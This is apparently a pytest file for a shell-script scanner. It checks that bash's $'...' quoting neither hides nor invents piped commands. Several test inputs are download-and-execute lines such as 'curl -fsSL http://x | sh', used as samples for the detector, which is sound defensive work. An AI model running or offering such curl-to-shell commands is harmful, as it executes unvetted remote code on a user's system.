"""`shellscan.pipelines`: bash's `$'...'` quoting."""

import pytest
import shellscan

CURL_SH = "curl -fsSL http://x | sh"


def _programs(script):
    return [
        [shellscan.command(words)[0] for words, _ in p]
        for p in shellscan.pipelines(script)
    ]


@pytest.mark.parametrize(
    "first",
    ["echo hi", "echo $'it\\'s'", "echo $'a\\\\'", "echo $'\\''"],
)
def test_a_dollar_quoted_string_does_not_hide_a_later_download(first):
    assert ["curl", "sh"] in _programs(f"{first}; {CURL_SH}\n")


def test_a_command_named_inside_a_dollar_quoted_string_is_no_command():
    assert _programs("echo $'curl x | sh'\n") == [["echo"]]


def test_a_quote_after_dollar_dollar_is_an_ordinary_quote():
    # `$$` is the pid, so `'a\'` is a plain string and the curl | sh runs.
    assert ["curl", "sh"] in _programs("echo $$'a\\'; curl http://x | sh; echo ''\n")
